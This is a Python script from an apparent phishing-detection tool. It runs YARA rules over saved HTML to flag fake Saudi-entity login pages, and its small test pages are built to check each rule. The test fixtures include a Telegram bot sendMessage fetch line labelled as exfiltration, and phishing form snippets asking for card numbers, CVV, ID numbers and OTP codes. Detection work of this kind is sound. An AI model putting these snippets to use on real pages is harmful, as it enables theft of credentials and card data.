# content.py: reads the HTML of a page (urlscan's copy, we never open the site)
# and runs our YARA rules on it (rules/radar_phishing.yar).
#
# Usage: python3 content.py test          -> check the rules on small made-up pages
#        python3 content.py page.html     -> run the rules on a saved HTML file
#
# Needs yara-python. On Ubuntu: sudo apt install python3-yara

import sys

import yara

RULES = yara.compile(filepath="rules/radar_phishing.yar")


def read_entity_names():
    # Saudi entity names (Arabic phrases from titles.txt + brand names from services.txt).
    names = []
    for file_name in ["titles.txt", "services.txt"]:
        try:
            with open(file_name, encoding="utf-8") as file:
                names = names + [line.strip().lower() for line in file
                                 if line.strip() and not line.startswith("#") and len(line.strip()) >= 4]
        except FileNotFoundError:
            pass
    return names


def normalize_arabic(text):
    # أبشر / ابشر / إبشر are the same word for us: remove hamza forms, taa marbuta, alif maqsura, tashkeel.
    for old, new in [("أ", "ا"), ("إ", "ا"), ("آ", "ا"), ("ٱ", "ا"), ("ة", "ه"), ("ى", "ي"), ("ؤ", "و"), ("ئ", "ي"), ("ـ", "")]:
        text = text.replace(old, new)
    return "".join(ch for ch in text if not ("\u064b" <= ch <= "\u0652"))


ENTITY_NAMES = [normalize_arabic(name) for name in read_entity_names()]


def scan_html(html):
    # Returns two lists: strong evidence and weak evidence (rule name + description).
    strong = []
    weak = []
    for match in RULES.match(data=html.encode("utf-8", errors="ignore")):
        text = match.rule + ": " + match.meta.get("description", "")
        if match.rule == "password_form":
            # A password box is normal on many sites. On a page that names a Saudi entity
            # (and is not the entity's own site), it is a fake login page.
            page = normalize_arabic(html.lower())
            named = [name for name in ENTITY_NAMES if name in page]
            if named:
                strong.append("fake login page: password form + '" + named[0] + "'")
                continue
        if match.meta.get("strength") == "strong":
            strong.append(text)
        else:
            weak.append(text)
    return strong, weak


# Small made-up pages, to check that each rule fires when it should and only then.
TESTS = [
    ("card form", '<form><input name="card_number"><input name="cvv"><input placeholder="MM/YY"></form>',
     ["card_form"]),
    ("telegram", "<script>fetch('https://api.telegram.org/bot123:abc/sendMessage?chat_id=1')</script>",
     ["telegram_exfil"]),
    ("id + otp", '<input placeholder="رقم الهوية"><input placeholder="رمز التحقق">',
     ["id_and_otp_form", "id_form"]),
    ("fee", "<p>ادفع رسوم التوصيل 12 ريال</p>", ["fee_bait"]),
    ("kit", "<form action='card.php'></form><a href='otp.php'>", ["kit_files"]),
    ("normal page", "<h1>Welcome</h1><p>Our shop sells coffee.</p>", []),
    ("login form", '<form><input type="password"></form>', ["password_form"]),
    ("apk", '<a href="/app/absher.apk">تحميل</a>', ["apk_download"]),
    ("refund", "<p>لديك مبلغ مسترد</p>", ["prize_refund_bait"]),
    ("suspend", "<p>سيتم إيقاف حسابك</p>", ["account_suspension_bait"]),
    ("investment", "<p>أرباح يومية مع أرامكو</p>", ["investment_bait"]),
    ("cvv text, no form", "<p>Never share your CVV with anyone.</p>", []),
]


def run_tests():
    failed = 0
    for name, html, expected in TESTS:
        found = sorted(match.rule for match in RULES.match(data=html.encode("utf-8")))
        ok = found == sorted(expected)
        if not ok:
            failed = failed + 1
        print("  ", "OK  " if ok else "FAIL", name.ljust(18), found)
    print("Failed:", failed, "of", len(TESTS))


def main():
    if len(sys.argv) >= 2 and sys.argv[1] == "test":
        run_tests()
    elif len(sys.argv) >= 2:
        with open(sys.argv[1], encoding="utf-8", errors="ignore") as file:
            strong, weak = scan_html(file.read())
        print("Strong:", strong)
        print("Weak:  ", weak)


if __name__ == "__main__":
    main()
